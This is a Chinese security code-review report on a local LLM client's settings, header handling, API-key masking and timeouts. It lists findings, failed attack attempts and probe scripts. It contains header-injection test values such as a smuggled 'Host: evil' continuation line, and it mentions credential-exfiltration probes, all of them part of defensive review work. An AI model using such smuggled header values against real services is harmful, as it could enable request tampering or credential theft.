### Q1　`status: 0` 的错误一旦走到 `sendError`，`res.writeHead(0)` 会抛异常 → handler 的 promise reject → Node 24 默认杀进程

**文件:行号**：`src/server/app.js:446`（`const status = err?.status ?? 500;`）

`??` 不把 `0` 当空值，`ProviderError` 的默认 status 就是 0（`openai.js:12`）。机制实测（`probe2.mjs`）：

```
sendError 自身抛了: ERR_HTTP_INVALID_STATUS_CODE - Invalid status code: 0
unhandledRejection: ERR_HTTP_INVALID_STATUS_CODE （Node 24 默认会杀掉进程）
```

**但现在打不到**：所有可能产生 status 0 的路由都恰好被兜住了 —— SSE 路径有 `streamSse` 的 try/catch（实测 `provider=nope` 时是 SSE `error` 事件，`status: 0`），`/api/models` 有自己的 502 分支，`memory.compact` 把 provider 异常吞成 `{ok:false}`。所以这条只能进「存疑」。**但它离出事只差一个新加的路由**（任何直接 `await provider.xxx()` 又不包 try 的 handler）。

修法（顺手就改，一行）：

```js
// src/server/app.js:446
const raw = err?.status;
const status = Number.isInteger(raw) && raw >= 400 && raw <= 599 ? raw : 500;
```

### Q2　`publicSettings` 的打码对 ≤8 字符的 key 是全量泄露

`settings.js:252` 的 `${key.slice(0,4)}••••${key.slice(-4)}`：真 key `"1234"` → 打码后 `"1234••••1234"`，一个字符都没藏。真 key 都很长，但本地 Ollama / LM Studio 的占位 token 常常就四五个字符。要不要对 `key.length <= 8` 走全 `•`？请作者定。

### Q3　`normalizeHeaders` 对非字符串静默转换；`authorization: ''` 静默消失

实测（`probe3.mjs` T6）：

```
null 值    → {}                     （整条静默丢弃）
数字值     → {"x-a":"5"}
嵌套对象   → {"x-a":"[object Object]"}
数组值     → {"x-a":"p,q"}
空 authorization → {}               （用户想「用空头覆盖」时会退回 Bearer <apiKey>）
```

`authorization: ''` 这一条最容易咬人：用户以为自己把鉴权头清空了，实际 `buildHeaders`（`auth.js:36`）看到「没有鉴权头 + 有 apiKey」，又补了一个 `Bearer <key>` 上去。要不要对这三个鉴权头单独报错而不是静默丢？请作者定。

### Q4　`/api/models` 的 20s 超时不接 `req` 的 abort，也不可配

`models.js:31` 的 `timeoutMs = 20_000` 是硬编码，`app.js:292` 不传。用户关掉设置面板后，服务端还要把这次上游请求跑满 20s（实测 `耗时 20118ms`）。要不要把 `req` 的 `close` 事件接成 `AbortSignal` 传进去？

### Q5　`AbortSignal.timeout(180_000)` 是对整条流计时，不是空闲计时

`openai.js:90`、`anthropic.js:94`、`gemini.js:66`。一次超过 3 分钟的**正常**长回复会被硬切。流式场景通常要的是「空闲超时」（每收到一个 chunk 就重置）。这一条不是本轮引入的，但既然在审「资源与并发」，得点出来。

### Q6　`CAVEDUCK_ENV_FORCE=1` 覆盖 headers 时不写 note

`settings.js:230-242`：headers 分支先 `continue` 了，`if (force && explicit.has(field)) notes.push(...)` 在它后面。其他字段强制覆盖都有 note，headers 没有。用户开了 FORCE 之后不会知道请求头被换掉了。

### Q7　鉴权头判定有两套实现

`settings.js:102` 的 `hasHeaderAuth`（不 trim）和 `auth.js:23` 的 `hasAuthHeader`（trim 过）。目前行为一致，但两份定义迟早分叉。建议 `settings.js` 直接 `import { hasAuthHeader } from '../providers/auth.js'` 并删掉本地那份（`auth.js` 不 import settings，不会成环）。

---

## ✅ 扛住了的攻击（我试过，没攻破）

这些是真跑过的，不是走过场：

1. **打码 key 回传**：`app.js:268` 的 `patch.apiKey.includes('••')` 守卫有效，且前端只在非空时才带 `apiKey`（`web/app.js:1354-1356`）。4 种长度的 key（6/11/12/40 字符）全部打码成含 `••` 的串，不可能被当成真 key 写回。
2. **请求头注入**：`\r\n` 注入、裸 `\r`、名字带空格、名字带冒号、`Content-Length`、`Transfer-Encoding`、`Host`、`Connection`、`" Content-Length "`（大小写+空格绕过）—— 全部被 `normalizeHeaders` 拦下并给出中文错误。
3. **文本形式里的续行注入**：`'x-a: v\n Host: evil'` 会被 `split(/\r?\n/)` 拆成两行、递归进对象路径，`Host` 照样被 `FORBIDDEN_HEADERS` 拦下。
4. **`explicit` 的 Set 引用**：任务描述里点名要查的那条 —— `loadSettings` 每次返回**新的** Set（`a !== b`、实例不同），外部 `add()` 不回传；`saveSettings` 里 `settingExplicit(cur).add(k)` 改的是副本，不会污染 `cur`。**这条没有 bug**。（`saveSettings` 后 explicit 从 17 变 17，是因为整份文件回写让所有键都成了 `file`，不是共享引用 —— 但那个回写行为本身是 F2 的一部分。）
5. **超时真的掐连接**：本地起一个「收下请求头就不说话」的 TCP 服务器，`listOpenAI({timeoutMs:400})` 427ms 返回，之后该服务器上残留 socket 数 **0**。`AbortSignal.timeout` 的 timer 是 unref 的（单独跑，进程 2ms 退出），不会拖住事件循环。
6. **`CAVEDUCK_HEADERS` 的坏输入**：坏 JSON、`{"host":"evil"}`、`["a"]`、`"just a string"` —— 全部被 catch 掉、给出 note、保留文件里的头，不崩。
7. **三个 provider 的「缺 key」判定一致**：`openai.js:73` / `anthropic.js:79` / `gemini.js:51` 都是 `!apiKey && !hasAuthHeader(headers)`，`complete()` 三处也一样。语义统一，没问题。
8. **上游 HTML / 上游挂住**：HTML → 502 + 可读消息；挂住 → 20s 后 502，**不阻塞事件循环**（期间其他请求正常）。
9. **前端不整份回传 `publicSettings`**：`web/app.js:1341-1356` 只发 `provider/baseUrl/model/temperature/maxTokens/budget/historyLimit/headers/apiKey`，`sources`/`hasKey`/`notes`/`providers`/`gateways`/`demoMode` 不会被 `coerce` 漏进文件。
10. **`normalizeHeaders` 的 40 条上限与 2048 长度上限**：都生效（`a.repeat(3000)` 被拦）。

---

## 我认为可以放行的部分

- **`buildHeaders` / `hasAuthHeader` / `lowerHeaders` 的整体形状**（`auth.js`）：三条规则（自定义头最后合并、有鉴权头就不补空 key、键统一小写）是对的，三个 provider 都复用同一份，测试也真的验到了发出去的头上。这一块不用动。
- **`FORBIDDEN_HEADERS` + 名字/值正则 + 数量/长度上限**：注入面挡得住，绕过尝试全部失败（见 ✅ 2/3/10）。只需把 S2 那个字符集收窄。
- **`loadSettings` 的 `explicit` 元信息设计**：不可枚举 Symbol + 读取时拷贝，隔离做得对，跨请求污染这条不存在。问题全在「谁来传它」，不在它本身。
- **`CAVEDUCK_ENV_FORCE` 的语义**（`settings.js:222`、`:226`、`:241`）：`1|true|yes` 都认，强制覆盖会写 note，行为符合注释。只有 Q6 那个 headers 分支的小缺口。
- **`/api/models` 的错误处理骨架**（`models.js` 整体）：不抛未捕获 rejection、超时真的中断、连接真的释放、上游非 2xx 带 status 和 body 片段回来。S7 只是文案不准，结构没问题。
- **网关预设 `GATEWAYS`**（`gateways.js`）：`x-opencode-session` 这个真正的坑被固化了，`opencode-go` 的 baseUrl 和头都对，id 无重复，`provider` 都指向真实存在的 provider，`tests/m7.mjs:400-410` 也覆盖到了。
- **`tests/m7.mjs` 的端到端那一段**（`:265-297`）：真起了一个 HTTP 网关，验的是「网关实际收到了什么头」，而不是 mock 断言。这是这份测试里最有价值的部分。

## 必须改才能放行的部分

按顺序，前三条不改不能放：

1. **F1** —— `chat.js:95` 的对象展开丢 meta。这是本轮要修的那个 bug 在真实路径上没修完，而且「越按默认值配越容易中招」。
2. **F2** —— `saveSettings` 把 demo 层的 `provider: 'fake'` 写进文件。原始事故的第二个入口，且比原来更隐蔽（`sources` 显示 `file`、`notes` 为空）。
3. **F3** —— `/api/models` 把已存 key 发给调用方指定的地址，无来源校验。至少要把「只收 application/json」和「目标 origin 变了就不带 key」这两道闸加上。
4. **S1** —— 显式清空被环境变量撤销。改 `isProvided` 一行，顺手就做了。
5. **S2** —— 头值字符集收到 ByteString，否则用户存一次全角字符就把自己锁死在「ByteString」报错里。
6. **S8** —— 至少补上 F1/F2 两条回归测试，否则下次重构还会踩。

S3/S4/S5/S6/S7 可以放到下一轮，但 S5/S6 建议一起改（都是「错误在错误的层被判成 502 / 被静默接受」）。

---

## 附：探针脚本

都在 `%TEMP%\caveduck-probe\`（不在仓库里），只 import 项目源码，不写项目文件：

| 脚本 | 覆盖 |
|---|---|
| `probe-priority.mjs` | H3 explicit 引用、H1/H1b 环境变量、H2 demo 污染、H5 空 headers、H6 env 坏 JSON、H17 provider 无校验、H18 二次 runtimeSettings |
| `probe2.mjs` | F1 端到端（真跑一轮 send）、H6 各种坏 env、status=0 → writeHead(0) 崩进程机制 |
| `probe3.mjs` | 超时/连接释放、body 阶段挂住、HTML 上游、`/api/models` 九种坏输入、20 种头注入、打码 key 四种长度 |
| `probe4.mjs` | 凭据外带、ENV_FORCE、U+2028/全角头值、会话级覆盖 × 环境变量、provider=nope 的 SSE 行为 |
| `probe5.mjs` | demo 污染端到端、text/plain 免预检外带、`body=null` 的 500 |
